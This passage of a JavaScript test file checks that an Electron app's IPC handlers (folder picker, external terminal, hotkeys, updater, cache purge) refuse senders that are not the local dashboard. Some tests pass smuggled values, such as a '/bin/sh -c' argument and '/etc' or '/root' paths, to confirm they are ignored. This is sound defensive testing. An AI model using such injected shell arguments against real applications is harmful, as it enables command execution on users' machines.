      ...options,
      dialogResult: { canceled: false, filePaths: [path.resolve(os.tmpdir(), "never")] },
    });
    h.registrar.registerShell();
    await assert.rejects(
      () => h.handlers.get("dashboard:pick-folder")(wslEvent(url)),
      (error) => {
        assert.equal(
          error && error.message,
          "dashboard:pick-folder is restricted to the local dashboard",
          label,
        );
        return true;
      },
    );
    assert.equal(h.dialogCalls.length, 0, `${label}: a rejected sender must not open a dialog`);
  }
});

test("dashboard:can-pick-folder answers false wherever the pick is refused", async () => {
  for (const [label, options, url] of PICK_REJECTIONS) {
    const h = harness(options);
    h.registrar.registerShell();
    assert.equal(await h.handlers.get("dashboard:can-pick-folder")(wslEvent(url)), false, label);
    assert.equal(h.dialogCalls.length, 0, `${label}: the probe must never open a dialog`);
  }
});

test("dashboard:can-pick-folder answers true on the local dashboard without opening a dialog", async () => {
  for (const portOwner of ["kirocrew", "service"]) {
    const h = harness({ primaryPortOwner: portOwner });
    h.registrar.registerShell();
    assert.equal(await h.handlers.get("dashboard:can-pick-folder")(wslEvent()), true, portOwner);
    assert.equal(h.dialogCalls.length, 0);
  }
});

// First-run setup's remote-crew exit stops the gateway this app started, so
// both channels take the same three-gate check as the folder pick, and a
// refused sender never reaches the supervisor.
test("first-run:use-remote-crew is refused outside the local dashboard and never reaches the supervisor", async () => {
  for (const [label, options, url] of PICK_REJECTIONS) {
    const h = harness(options);
    h.registrar.registerShell();
    await assert.rejects(
      () => h.handlers.get("first-run:use-remote-crew")(wslEvent(url)),
      (error) => {
        assert.equal(
          error && error.message,
          "first-run:use-remote-crew is restricted to the local dashboard",
          label,
        );
        return true;
      },
    );
    assert.equal(
      h.gatewayCalls.filter(([name]) => name === "switchToRemoteCrew").length,
      0,
      `${label}: a rejected sender must not start a switch`,
    );
  }
});

test("first-run:can-use-remote-crew answers false wherever the switch is refused", async () => {
  for (const [label, options, url] of PICK_REJECTIONS) {
    const h = harness(options);
    h.registrar.registerShell();
    assert.equal(await h.handlers.get("first-run:can-use-remote-crew")(wslEvent(url)), false, label);
    assert.equal(
      h.gatewayCalls.filter(([name]) => name === "canSwitchToRemoteCrew").length,
      0,
      `${label}: a rejected sender is answered without asking the supervisor`,
    );
  }
});

test("first-run remote-crew channels pass the sender's own window to the supervisor", async () => {
  const owner = { fake: "main-window" };
  for (const can of [true, false]) {
    const h = harness({ wslOwner: owner, canSwitchToRemoteCrew: can, switchOutcome: "cancelled" });
    h.registrar.registerShell();
    assert.equal(await h.handlers.get("first-run:can-use-remote-crew")(wslEvent()), can);
    assert.equal(await h.handlers.get("first-run:use-remote-crew")(wslEvent()), "cancelled");
    assert.deepEqual(lastCall(h.gatewayCalls, "canSwitchToRemoteCrew"), ["canSwitchToRemoteCrew", owner]);
    assert.deepEqual(lastCall(h.gatewayCalls, "switchToRemoteCrew"), ["switchToRemoteCrew", owner]);
  }
});

test("first-run:can-use-remote-crew is a strict boolean", async () => {
  const h = harness({ canSwitchToRemoteCrew: "yes" });
  h.registrar.registerShell();
  assert.equal(await h.handlers.get("first-run:can-use-remote-crew")(wslEvent()), false);
});

test("dashboard:pick-folder returns null when the dialog yields no absolute folder", async () => {
  for (const [label, dialogResult] of [
    ["cancelled", { canceled: true, filePaths: [] }],
    ["cancelled with a stale path", { canceled: true, filePaths: [path.resolve(os.tmpdir(), "x")] }],
    ["no paths", { canceled: false, filePaths: [] }],
    ["relative path", { canceled: false, filePaths: ["relative/dir"] }],
    ["empty path", { canceled: false, filePaths: [""] }],
    ["non-string path", { canceled: false, filePaths: [42] }],
    ["malformed result", null],
  ]) {
    const h = harness({ dialogResult });
    h.registrar.registerShell();
    assert.equal(await h.handlers.get("dashboard:pick-folder")(wslEvent()), null, label);
    assert.equal(h.dialogCalls.length, 1, `${label}: exactly one dialog`);
  }
});

test("dashboard:pick-folder returns the chosen folder and ignores renderer-supplied options", async () => {
  const chosen = path.resolve(os.tmpdir(), "picked-project");
  const owner = { fake: "dashboard-window" };
  const h = harness({ wslOwner: owner, dialogResult: { canceled: false, filePaths: [chosen] } });
  h.registrar.registerShell();
  const event = wslEvent();
  const result = await h.handlers.get("dashboard:pick-folder")(
    event,
    { defaultPath: "/etc", properties: ["openFile", "multiSelections"], filters: [] },
    "/root",
  );
  assert.equal(result, chosen);
  // The dialog is parented to the sender's own window and takes ONLY the fixed
  // options: an object in place of a start folder opens in the home folder.
  assert.deepEqual(h.dialogCalls, [[owner, { properties: ["openDirectory"], defaultPath: os.homedir() }]]);
  assert.deepEqual(
    lastCall(h.windowCalls, "windowForWebContents").slice(1),
    [event.sender],
  );
  assert.equal(
    h.logs.some((line) => line.includes(chosen) || line.includes("picked-project")),
    false,
    "the chosen folder must never be logged",
  );
});

test("dashboard:pick-folder starts the dialog in the page's folder when it is a directory", async () => {
  const startFolder = __dirname;
  const h = harness({ dialogResult: { canceled: true, filePaths: [] } });
  h.registrar.registerShell();
  assert.equal(await h.handlers.get("dashboard:pick-folder")(wslEvent(), startFolder), null);
  assert.equal(h.dialogCalls.length, 1);
  assert.deepEqual(h.dialogCalls[0].at(-1), { properties: ["openDirectory"], defaultPath: startFolder });
});

test("dashboard:pick-folder opens one dialog at a time", async () => {
  const chosen = path.resolve(os.tmpdir(), "first-pick");
  let release;
  const pending = new Promise((resolve) => { release = resolve; });
  const h = harness({ dialogResult: () => pending });
  h.registrar.registerShell();
  const handler = h.handlers.get("dashboard:pick-folder");

  const first = handler(wslEvent());
  // The gate's port probe is asynchronous: wait until the first call has
  // actually reached the dialog before asking again.
  for (let hop = 0; hop < 50 && h.dialogCalls.length === 0; hop += 1) {
    await new Promise((resolve) => setImmediate(resolve));
  }
  assert.equal(h.dialogCalls.length, 1);
  assert.equal(await handler(wslEvent()), null, "a second pick while one is open answers null");
  assert.equal(h.dialogCalls.length, 1, "the second pick must not open another dialog");

  release({ canceled: false, filePaths: [chosen] });
  assert.equal(await first, chosen);

  // Once the first dialog has settled, a new pick opens a new dialog.
  await handler(wslEvent());
  assert.equal(h.dialogCalls.length, 2);
});

test("dashboard:pick-folder rejects when the dialog fails to open, without naming a path", async () => {
  const h = harness({
    dialogResult: () => { throw new Error("dialog backend unavailable"); },
  });
  h.registrar.registerShell();
  await assert.rejects(
    () => h.handlers.get("dashboard:pick-folder")(wslEvent()),
    (error) => {
      assert.equal(error && error.message, "dashboard:pick-folder could not open the folder dialog");
      return true;
    },
  );
  assert.ok(
    h.logs.some((line) => line === "dashboard:pick-folder failed: dialog backend unavailable"),
    h.logs.join("\n"),
  );
  // The in-flight latch is released by a failure too.
  h.electron.dialog.showOpenDialog = async () => ({ canceled: true, filePaths: [] });
  assert.equal(await h.handlers.get("dashboard:pick-folder")(wslEvent()), null);
});

// ── external terminal ─────────────────────────────────────────────────────

/** A stand-in for external-terminal.js that records what the registrar asks. */
function fakeExternalTerminal({
  installed = ["kitty", "wezterm"],
  launchResult = { ok: true, app: "kitty" },
  platformHasTerminals = true,
} = {}) {
  const calls = [];
  const labels = { kitty: "kitty", wezterm: "WezTerm" };
  return {
    calls,
    platformHasTerminals: () => platformHasTerminals,
    detectTerminals: () => {
      calls.push(["detect"]);
      return installed.map((id) => ({ id, label: labels[id] || id }));
    },
    launchFromGrant: async (grant, deps) => {
      calls.push(["launch", grant, deps]);
      return launchResult;
    },
  };
}

const GRANT = "g".repeat(43);

// The three ways a window fails the local-dashboard gate, each as harness
// options plus the event it sends.
const NOT_LOCAL_WINDOWS = [
  // Wrong origin: a connection window pointed at a remote gateway.
  ["a remote origin", {}, () => wslEvent("https://remote.example/chat")],
  // Right origin but the window's gateway is remote (an SSH tunnel on loopback).
  ["a remote gateway behind a tunnel", { wslGatewayLocal: false }, () => wslEvent()],
  // The primary port is held by something other than this shell's gateway.
  ["a foreign port holder", { primaryPortOwner: "foreign" }, () => wslEvent()],
];

test("external-terminal:open rejects a sender that is not the local dashboard", async () => {
  for (const [why, opts, event] of NOT_LOCAL_WINDOWS) {
    const ext = fakeExternalTerminal();
    const h = harness({ externalTerminal: ext, ...opts });
    h.registrar.registerShell();
    await assert.rejects(
      () => h.handlers.get("external-terminal:open")(event(), GRANT),
      { message: "external-terminal:open is restricted to the local dashboard" },
    );
    assert.deepEqual(ext.calls, [], `${why}: a rejected sender reaches no launch`);
  }
});

// A desktop window reaching a remote crew through an SSH tunnel reads as a
// direct-local request to that crew, so the renderer does ask. The answer is
// "not capable", not a rejection: a rejection reads as a failed check, whose
// notice and Retry could never clear for that window.
test("external-terminal:detect answers a window that is not the local dashboard as not capable", async () => {
  for (const [why, opts, event] of NOT_LOCAL_WINDOWS) {
    const ext = fakeExternalTerminal();
    const h = harness({ externalTerminal: ext, ...opts });
    h.registrar.registerShell();
    assert.deepEqual(
      await h.handlers.get("external-terminal:detect")(event()),
      { apps: [], capable: false },
      `${why}: answered as not capable`,
    );
    assert.deepEqual(ext.calls, [], `${why}: a refused window reaches no detection`);
    assert.ok(
      h.logs.some((line) => line.startsWith("external-terminal:detect rejected")),
      `${why}: the refusal is still logged`,
    );
  }
});

test("external-terminal:detect lists the installed allowlisted apps only", async () => {
  const h = harness({ externalTerminal: fakeExternalTerminal() });
  h.registrar.registerShell();
  assert.deepEqual(await h.handlers.get("external-terminal:detect")(wslEvent()), {
    apps: [{ id: "kitty", label: "kitty" }, { id: "wezterm", label: "WezTerm" }],
    capable: true,
  });
  assert.equal(h.store.writes.length, 0, "the pick lives in gateway config, not the shell's store");
});

// Windows has no allowlisted app, so Settings would offer a picker whose only
// choice is None. Not capable hides the row instead.
test("external-terminal:detect answers a platform with no allowlisted app as not capable", async () => {
  const ext = fakeExternalTerminal({ platformHasTerminals: false });
  const h = harness({ externalTerminal: ext });
  h.registrar.registerShell();
  assert.deepEqual(await h.handlers.get("external-terminal:detect")(wslEvent()), { apps: [], capable: false });
  assert.deepEqual(ext.calls, [], "nothing is probed on a platform with no allowlisted app");
});

test("external-terminal:detect still rejects when detection itself fails on a local window", async () => {
  const ext = fakeExternalTerminal();
  ext.detectTerminals = () => { throw new Error("probe failed"); };
  const h = harness({ externalTerminal: ext });
  h.registrar.registerShell();
  await assert.rejects(() => h.handlers.get("external-terminal:detect")(wslEvent()), { message: "probe failed" });
});

test("external-terminal:open launches only through a gateway grant redeemed with the internal secret", async () => {
  const ext = fakeExternalTerminal();
  const h = harness({ externalTerminal: ext, internalSecret: "s3cret" });
  h.registrar.registerShell();
  // A second argument naming an app, a path or an argv is ignored: the renderer
  // hands over the opaque grant and nothing else.
  const result = await h.handlers.get("external-terminal:open")(wslEvent(), GRANT, "/bin/sh", ["-c", "x"]);
  assert.deepEqual(result, { ok: true, app: "kitty" });
  const launches = ext.calls.filter(([n]) => n === "launch");
  assert.equal(launches.length, 1);
  const [, grant, deps] = launches[0];
  assert.equal(grant, GRANT);
  assert.equal(deps.backendUrl, "http://localhost:5476", "redeemed at this shell's own gateway");
  assert.equal(deps.getSecret(), "s3cret");
  assert.equal(typeof deps.fetchFn, "function");
  assert.equal(h.shellCalls.length, 0, "nothing reaches shell.openPath or any shell method");
});

test("external-terminal:open reads the internal secret for this shell's own gateway URL", async () => {
  const ext = fakeExternalTerminal();
  const h = harness({ externalTerminal: ext, internalSecret: "s3cret" });
  h.registrar.registerShell();
  await h.handlers.get("external-terminal:open")(wslEvent(), GRANT);
  const [, , deps] = ext.calls.find(([n]) => n === "launch");
  // redeemGrant calls getSecret() with no argument, so the registrar's
  // getSecret must name the gateway URL itself.
  assert.equal(deps.getSecret(), "s3cret");
  assert.deepEqual(h.secretReads, ["http://localhost:5476"]);
});

test("external-terminal:open passes a refusal through for the renderer to fall back", async () => {
  const ext = fakeExternalTerminal({ launchResult: { ok: false, error: "no-grant" } });
  const h = harness({ externalTerminal: ext });
  h.registrar.registerShell();
  assert.deepEqual(
    await h.handlers.get("external-terminal:open")(wslEvent(), GRANT),
    { ok: false, error: "no-grant" },
  );
});

test("the registrar's default external terminal is the real allowlist module", () => {
  assert.match(SOURCE, /externalTerminal = require\("\.\/external-terminal"\)/);
});

test("bind and unregister remain owned by the dedicated hotkey helper", () => {
  const h = harness({ storeValues: { globalHotkey: "Ctrl+Alt+Test" } });
  const bound = h.registrar.bindGlobalHotkey();
  assert.deepEqual(bound, { accelerator: "Ctrl+Alt+Test", bound: true });
  assert.equal(h.hotkey.state.binds.length, 1);
  assert.equal(h.hotkey.state.binds[0].saved, "Ctrl+Alt+Test");
  assert.strictEqual(h.hotkey.state.binds[0].handler, h.registrar.summonDashboard);

  h.registrar.registerShell();
  assert.deepEqual(h.handlers.get("global-hotkey:get")({}), {
    accelerator: "Ctrl+Alt+Test",
    requested: "Ctrl+Alt+Test",
    default: "Test+Shift+K",
  });
  h.registrar.unregisterGlobalHotkey();
  assert.equal(h.hotkey.state.unregisters, 1);
  assert.equal(h.hotkey.state.current, "");
});

test("global-hotkey:set stores the recorded shortcut and binds it without a restart", async () => {
  const h = harness({ storeValues: { globalHotkey: "" } });
  h.registrar.registerShell();
  const set = h.handlers.get("global-hotkey:set");

  assert.deepEqual(await set(wslEvent(), "Alt+Shift+J"), {
    accelerator: "Alt+Shift+J",
    requested: "Alt+Shift+J",
    default: "Test+Shift+K",
  });
  assert.equal(h.store.data.globalHotkey, "Alt+Shift+J");
  assert.equal(h.hotkey.state.binds.length, 1);
  assert.equal(h.hotkey.state.binds[0].saved, "Alt+Shift+J");
  assert.strictEqual(h.hotkey.state.binds[0].handler, h.registrar.summonDashboard);

  // Clearing stores "", the spelling that means "turned off".
  assert.deepEqual(await set(wslEvent(), ""), {
    accelerator: "",
    requested: "",
    default: "Test+Shift+K",
  });
  assert.strictEqual(h.store.data.globalHotkey, "");
  assert.equal(h.hotkey.state.binds.length, 2);
});

test("global-hotkey:set refuses a value the recorder cannot produce", async () => {
  const h = harness({ storeValues: { globalHotkey: "Alt+Shift+J" } });
  h.registrar.registerShell();
  for (const bad of ["K", "Shift+K", 7, null, undefined]) {
    await assert.rejects(
      () => h.handlers.get("global-hotkey:set")(wslEvent(), bad),
      { message: "global-hotkey:set: not a shortcut the recorder can produce" },
    );
  }
  assert.deepEqual(h.store.writes, [], "a refused value is never stored");
  assert.deepEqual(h.hotkey.state.binds, [], "a refused value is never bound");
});

test("global-hotkey:set rejects a sender that is not the local dashboard", async () => {
  for (const [why, opts, event] of NOT_LOCAL_WINDOWS) {
    const h = harness({ storeValues: { globalHotkey: "" }, ...opts });
    h.registrar.registerShell();
    await assert.rejects(
      () => h.handlers.get("global-hotkey:set")(event(), "Alt+Shift+J"),
      { message: "global-hotkey:set is restricted to the local dashboard" },
    );
    assert.deepEqual(h.store.writes, [], `${why}: a rejected sender stores nothing`);
    assert.deepEqual(h.hotkey.state.binds, [], `${why}: a rejected sender binds nothing`);
  }
});

test("global-hotkey:set applies requests in arrival order, whichever gate probe ends first", async () => {
  const h = harness({ storeValues: { globalHotkey: "Alt+Shift+K" } });
  h.registrar.registerShell();
  const set = h.handlers.get("global-hotkey:set");
  // The first request's port probe is held open; the second one's is instant.
  let releaseFirstProbe;
  const firstProbe = new Promise((resolve) => { releaseFirstProbe = () => resolve("kirocrew"); });
  let probes = 0;
  h.gateway.probePrimaryPortOwner = () => {
    probes += 1;
    return probes === 1 ? firstProbe : Promise.resolve("kirocrew");
  };

  const recorded = set(wslEvent(), "Alt+Shift+J");
  const cleared = set(wslEvent(), "");
  // Give the later request every chance to overtake before the first is let go.
  await new Promise((resolve) => setImmediate(resolve));
  assert.deepEqual(h.store.writes, [], "the Clear waits behind the recording sent before it");
  releaseFirstProbe();

  assert.equal((await recorded).accelerator, "Alt+Shift+J");
  assert.equal((await cleared).accelerator, "");
  assert.deepEqual(h.store.writes, [["globalHotkey", "Alt+Shift+J"], ["globalHotkey", ""]]);
  assert.strictEqual(h.store.data.globalHotkey, "", "the user's last action wins");
});

test("a refused global-hotkey:set does not block the requests after it", async () => {
  const h = harness({ storeValues: { globalHotkey: "" } });
  h.registrar.registerShell();
  const set = h.handlers.get("global-hotkey:set");
  await assert.rejects(() => set(wslEvent(), "K"));
  assert.equal((await set(wslEvent(), "Alt+Shift+J")).accelerator, "Alt+Shift+J");
});

test("the preload withholds the hotkey setter from a window on a remote gateway", () => {
  const preload = fs.readFileSync(path.join(__dirname, "..", "preload.js"), "utf8");
  assert.match(
    preload,
    /\.\.\.\(REMOTE_GATEWAY \? \{\} : \{\s*setGlobalHotkey: \(accelerator\) =>\s*ipcRenderer\.invoke\("global-hotkey:set", String\(accelerator\)\),\s*\}\),/,
  );
});

test("every channel a preload calls has a main-process owner", () => {
  // The reverse direction of the shell test: an invoke with no handler rejects
  // and a send with no listener is dropped, both silently for the user.
  const h = harness({ downloadExpectations: { register() {} } });
  h.registrar.registerShell();
  h.registerUpdater(h.registrar);
  const outside = channelsRegisteredOutsideRegistrar();
  const { invoked, sent } = preloadChannels();
  for (const channel of invoked) {
    assert.ok(h.handlers.has(channel) || outside.has(channel), `a preload invokes ${channel} but nothing handles it`);
  }
  for (const channel of sent) {
    assert.ok(h.listeners.has(channel) || outside.has(channel), `a preload sends ${channel} but nothing listens on it`);
  }
});

test("registerUpdater owns the preload's update handlers and preserves lazy gateway hooks", async () => {
  const updater = updaterHandle({ disabled: "test-disabled" });
  let initCalls = 0;
  let deps;
  const h = harness({
    storeValues: { autoDownloadUpdates: true },
    initAutoUpdate(options) {
      initCalls += 1;
      deps = options;
      return updater;
    },
  });

  assert.strictEqual(h.registerUpdater(h.registrar), updater);
  assert.deepEqual([...h.handlers.keys()].sort(), UPDATE_HANDLES);
  // One listener: update:notify-policy-governed (ipcMain.on, not ipcMain.handle).
  assert.equal(h.listeners.size, 1);
  assert.equal(h.listeners.has("update:notify-policy-governed"), true,
    "registerUpdater must install the update:notify-policy-governed listener");
  assert.equal(initCalls, 1);
  assert.strictEqual(deps.app, h.electron.app);
  assert.strictEqual(deps.autoUpdater, h.updaterPackage.autoUpdater);
  assert.equal(h.gatewayCalls.length, 0, "registration must not touch gateway state");

  // Idempotence must not initialize again or duplicate ipcMain.handle calls.
  assert.strictEqual(h.registrar.registerUpdater(), updater);
  assert.equal(initCalls, 1);
  assert.deepEqual([...h.handlers.keys()].sort(), UPDATE_HANDLES);

  assert.equal(await deps.stopGateway(), "stopped");
  deps.onInstallDispatched();
  deps.onInstallFailed();
  assert.deepEqual(h.gatewayCalls.map(([name]) => name), [
    "stopForUpdate",
    "onInstallDispatched",
    "onInstallFailed",
  ]);

  deps.onUpdateState({ phase: "available" });
  assert.deepEqual(h.sentUpdates, [["update-state", { phase: "available", policyGoverned: false }]]);

  // Updates are silent: the updater is handed nothing that raises an OS
  // notification or a dialog.
  for (const key of ["notifyUpdateFound", "Notification", "dialog"]) {
    assert.equal(key in deps, false, `initAutoUpdate must not be handed ${key}`);
  }

  assert.deepEqual(h.handlers.get("update:get-info")(), {
    version: "2.0.0",
    packaged: true,
    disabled: "test-disabled",
    policyGoverned: false,
    overnightFailed: "",
    installRetryFailed: "",
  });
  assert.deepEqual(h.handlers.get("update:check")(), { ok: true });
  assert.deepEqual(h.handlers.get("update:download")(), { ok: true });
  assert.deepEqual(await h.handlers.get("update:install")(), { ok: true });
  assert.deepEqual(updater.calls, ["check", "download", "install"]);

  // The policy-governed listener wires isPolicyGoverned in initAutoUpdate.
  // It must be a function (not a static boolean) so the lane re-checks each call.
  assert.strictEqual(typeof deps.isPolicyGoverned, "function",
    "isPolicyGoverned must be a live function, not a captured boolean");
  // null, not false: the dashboard has not reported yet, so there is no verdict to act on.
  assert.equal(deps.isPolicyGoverned(), null, "governance has no live verdict before the dashboard reports");

  // Build a minimal fake event that satisfies assertLocalDashboard's three gates.
  // The harness's windows mock already returns true for isGatewayLocalForWindow
  // and resolves "kirocrew" from probePrimaryPortOwner.
  let nextId = 1;
  const makeEvent = (url = "http://localhost:5476/") => {
    const id = nextId++;
    const destroyedListeners = [];
    const sender = {
      id,
      getURL: () => url,
      once: (event, fn) => { if (event === "destroyed") destroyedListeners.push(fn); },
    };
    return {
      sender,
      senderFrame: { url },
      _destroy: () => destroyedListeners.forEach(fn => fn()),
    };
  };

  // Basic set/clear from the same origin.
  const ev1 = makeEvent();
  await h.listeners.get("update:notify-policy-governed")(ev1, true);
  assert.equal(deps.isPolicyGoverned(), true, "listener must update the closure");
  await h.listeners.get("update:notify-policy-governed")(ev1, false);
  assert.equal(deps.isPolicyGoverned(), false);

  // A sender from a different origin must NOT set governance.
  const evForeign = makeEvent("http://other-host:5476/");
  await h.listeners.get("update:notify-policy-governed")(evForeign, true);
  assert.equal(deps.isPolicyGoverned(), false, "foreign origin must not set governance");

  // Destroying the source window drops it from the governing set without an
  // explicit false. Whether that CLEARS governance is platform-dependent: macOS
  // keeps the app alive after its last window closes (Cmd+W is not Cmd+Q), so
  // the handler deliberately holds governance until a reopened window re-reports
  // it, leaving the feed lane stood down rather than racing the policy provider
  // for the same install. Every other platform exits with its last window, so
  // clearing there cannot strand the flag.
  //
  // The handler reads process.platform and electron.BaseWindow itself, and
  // this harness opens no window, so darwin always takes the hold branch here.
  const holdsGovernanceWithNoWindowOpen = process.platform === "darwin";
  const ev2 = makeEvent();
  await h.listeners.get("update:notify-policy-governed")(ev2, true);
  assert.equal(deps.isPolicyGoverned(), true, "governance set before destroy");
  ev2._destroy();
  assert.equal(deps.isPolicyGoverned(), holdsGovernanceWithNoWindowOpen,
    "a destroyed source window clears governance unless macOS has no window left");

  // Multi-window: closing one window must NOT clear governance while another window
  // is still governed. This is the bug where `governanceSourceId` was a single id.
  const evA = makeEvent();
  const evB = makeEvent();
  await h.listeners.get("update:notify-policy-governed")(evA, true);
  await h.listeners.get("update:notify-policy-governed")(evB, true);
  assert.equal(deps.isPolicyGoverned(), true, "both windows governed");
  evB._destroy(); // close the second window
  assert.equal(deps.isPolicyGoverned(), true,
    "closing one window must not clear governance while another remains governed");
  evA._destroy(); // close the first window too
  assert.equal(deps.isPolicyGoverned(), holdsGovernanceWithNoWindowOpen,
    "governance clears when all windows close, except on macOS where the app outlives them");

  // A dashboard window is a BaseWindow, not a BrowserWindow: while one is still
  // open, destroying the last governing sender clears governance on macOS too.
  h.electron.BaseWindow = { getAllWindows: () => [{ isDestroyed: () => false }] };
  const evLast = makeEvent();
  await h.listeners.get("update:notify-policy-governed")(evLast, true);
  evLast._destroy();
  assert.equal(deps.isPolicyGoverned(), false,
    "a destroyed governing window clears governance while a dashboard window remains open");
  delete h.electron.BaseWindow;

  // Remote-gateway gate: a harness that simulates a non-kirocrew port owner
  // (SSH tunnel holding the primary port) must reject governance via gate 3.
  {
    let remoteDeps;
    const remoteUpdater = updaterHandle();
    const hRemote = harness({
      primaryPortOwner: "ssh-tunnel",
      initAutoUpdate(options) { remoteDeps = options; return remoteUpdater; },
    });
    assert.strictEqual(hRemote.registerUpdater(hRemote.registrar), remoteUpdater);
    const evRemote = makeEvent();
    await hRemote.listeners.get("update:notify-policy-governed")(evRemote, true);
    assert.equal(remoteDeps.isPolicyGoverned(), null,
      "SSH tunnel on primary port must not set governance (gate 3 rejection)");
  }

  // Different-bundle gate: a harness that simulates a gateway from another
  // desktop bundle (isCurrentBundleGateway = false) must reject governance.
  {
    let otherDeps;
    const otherUpdater = updaterHandle();
    const hOther = harness({
      isCurrentBundleGateway: false,
      initAutoUpdate(options) { otherDeps = options; return otherUpdater; },
    });
    assert.strictEqual(hOther.registerUpdater(hOther.registrar), otherUpdater);
    const evOther = makeEvent();
    await hOther.listeners.get("update:notify-policy-governed")(evOther, true);
    assert.equal(otherDeps.isPolicyGoverned(), null,
      "gateway from another desktop bundle must not set governance (gate 4 rejection)");
  }

  assert.deepEqual(h.handlers.get("update:set-channel")({}, "nightly"), {
    ok: false,
    error: "invalid channel: nightly",
  });
  assert.equal(h.store.data.updateChannel, undefined);
  assert.equal(h.handlers.get("update:set-channel")({}, "insider").ok, true);
  assert.equal(h.store.data.updateChannel, "insider");
  assert.deepEqual(await h.handlers.get("update:set-auto-download")({}, "yes"), {
    ok: false,
    error: "invalid value: string",
  });
  const answer = await h.handlers.get("update:set-auto-download")({}, false);
  assert.equal(answer.ok, true);
  assert.equal(h.store.data.autoDownloadUpdates, true, "the app writes no switch of its own");
});

// The app's auto-download is the gateway's overnight_update switch (off by
// default), and an old value of the app's own switch does not carry over.
test("the app's auto-download follows overnight_update and ignores an old autoDownloadUpdates value", () => {
  let deps;
  const h = harness({
    storeValues: { autoDownloadUpdates: false },
    initAutoUpdate(options) {
      deps = options;
      return updaterHandle();
    },
  });
  h.registerUpdater(h.registrar);
  // Nothing downloads before the gateway's switch is read this run
  // (overnight-update.test.js drives the read itself).
  assert.equal(deps.getAutoDownloadPreference(), false, "the switch is not read yet");
  assert.equal(overnight.overnightPreference(h.store), false, "an empty cache is off, the default");
  h.store.data.overnightUpdate = true;
  assert.equal(overnight.overnightPreference(h.store), true, "an ON on the new switch wins over the old OFF");
  h.store.data.overnightUpdate = false;
  assert.equal(overnight.overnightPreference(h.store), false, "an OFF on the new switch is kept");
});

test("update:set-channel refuses while the policy requires a channel, and hands it to the updater", () => {
  const updater = updaterHandle();
  let deps;
  const h = harness({
    getRequiredChannel: () => "stable",
    initAutoUpdate(options) {
      deps = options;
      return updater;
    },
  });
  h.registerUpdater(h.registrar);
  assert.equal(deps.getRequiredChannel(), "stable");
  const answer = h.handlers.get("update:set-channel")({}, "insider");
  assert.equal(answer.ok, false);
  assert.equal(answer.code, "locked_by_policy");
  assert.equal(h.store.data.updateChannel, undefined, "nothing is stored");
  assert.deepEqual(updater.calls, [], "no check is started");
  // Naming the required channel itself is accepted, as the backend accepts it.
  assert.equal(h.handlers.get("update:set-channel")({}, "stable").ok, true);
  assert.equal(h.store.data.updateChannel, "stable");
});

test("an oss build hands the updater no required channel and keeps the switcher", () => {
  let deps;
  const h = harness({
    initAutoUpdate(options) {
      deps = options;
      return updaterHandle();
    },
  });
  h.registerUpdater(h.registrar);
  assert.equal(deps.getRequiredChannel(), "");
  assert.equal(h.handlers.get("update:set-channel")({}, "insider").ok, true);
  assert.equal(h.store.data.updateChannel, "insider");
});

test("an updater that cannot run the overnight cycle still settles last night's record", () => {
  // The app already runs 9.8.7, the version last night's failed restart queued.
  const h = harness({
    storeValues: {
      overnightUpdateRecord: { from: "9.8.6", to: "9.8.7", settled: true },
      overnightUpdateNotice: "9.8.7",
    },
    initAutoUpdate() {
      return updaterHandle();
    },
  });
  h.registerUpdater(h.registrar);
  assert.equal(h.store.data.overnightUpdateNotice, "", "the stale notice is dropped before any gateway takes it");
});

test("updater initialization is fail-open and still installs all IPC", async () => {
  const h = harness({
    initAutoUpdate() {
      throw new Error("malformed test feed");
    },
  });

  const disabled = h.registerUpdater(h.registrar);
  assert.equal(disabled.disabled, "init-failed");
  assert.deepEqual([...h.handlers.keys()].sort(), UPDATE_HANDLES);
  assert.match(h.logs.join("\n"), /continuing WITHOUT auto-update/);
  assert.match(h.logs.join("\n"), /malformed test feed/);
  assert.deepEqual(h.handlers.get("update:get-info")(), {
    version: "9.8.7",
    packaged: true,
    disabled: "init-failed",
    policyGoverned: false,
    overnightFailed: "",
    installRetryFailed: "",
  });
  assert.deepEqual(h.handlers.get("update:check")(), { ok: true });
  assert.deepEqual(h.handlers.get("update:download")(), { ok: true });
  assert.deepEqual(await h.handlers.get("update:install")(), { ok: true });
  assert.equal(h.gatewayCalls.length, 0, "fail-open registration must not boot or stop gateway");
});

test("pane:clear-http-cache purges only a loopback pane origin's HTTP cache", async () => {
  const h = harness();
  h.registrar.registerShell();
  const handler = h.handlers.get("pane:clear-http-cache");
  const purges = [];
  // A sender the three-gate local-dashboard check accepts: served by this
  // shell's own gateway URL, in a window whose gateway is local, primary port
  // held by kirocrew (the harness defaults).
  const event = {
    sender: { session: { clearData: async (opts) => { purges.push(opts); } } },
    senderFrame: { url: "http://localhost:5476/instances" },
  };

  assert.equal(await handler(event, "http://localhost:7778"), true);
  assert.deepEqual(purges, [{ origins: ["http://localhost:7778"], dataTypes: ["cache"] }]);
  assert.ok(h.logs.some((l) => l.includes("clear-http-cache origin=http://localhost:7778 cleared")));

  // The shell's own origin, a non-loopback host, a URL with a path, and junk
  // are all refused without touching the session.
  for (const bad of ["http://localhost:5476", "https://example.com", "http://localhost:7778/x", "", 42]) {
    assert.equal(await handler(event, bad), false, `refused ${String(bad)}`);
  }
  assert.equal(purges.length, 1);

  // A session that cannot purge, or one whose purge throws, answers false
  // rather than rejecting into the renderer.
  const local = { senderFrame: { url: "http://localhost:5476/instances" } };
  assert.equal(await handler({ ...local, sender: {} }, "http://localhost:7778"), false);
  const throwing = { ...local, sender: { session: { clearData: async () => { throw new Error("boom"); } } } };
  assert.equal(await handler(throwing, "http://localhost:7778"), false);
  assert.ok(h.logs.some((l) => l.includes("clear-http-cache origin=http://localhost:7778 failed: boom")));
});

test("pane:clear-http-cache is gated to the local dashboard sender", async () => {
  // The same preload serves a connection window pointed at a REMOTE gateway;
  // it must not be able to evict a loopback origin's cache on this machine.
  const h = harness();
  h.registrar.registerShell();
  const handler = h.handlers.get("pane:clear-http-cache");
  const purges = [];
  const session = { clearData: async (opts) => { purges.push(opts); } };
  for (const url of ["http://localhost:7778/", "https://crew.example.com/instances", "about:blank"]) {
    await assert.rejects(
      handler({ sender: { session }, senderFrame: { url } }, "http://localhost:7779"),
      /pane:clear-http-cache is restricted to the local dashboard/,
      `rejected sender ${url}`,
    );
  }
  assert.equal(purges.length, 0);
  assert.ok(h.logs.some((l) => l.includes("pane:clear-http-cache rejected for sender origin")));

  // Gate 3: a primary port held by something other than this shell's gateway
  // refuses even a correctly-originated sender.
  const foreign = harness({ primaryPortOwner: "unknown" });
  foreign.registrar.registerShell();
  await assert.rejects(
    foreign.handlers.get("pane:clear-http-cache")(
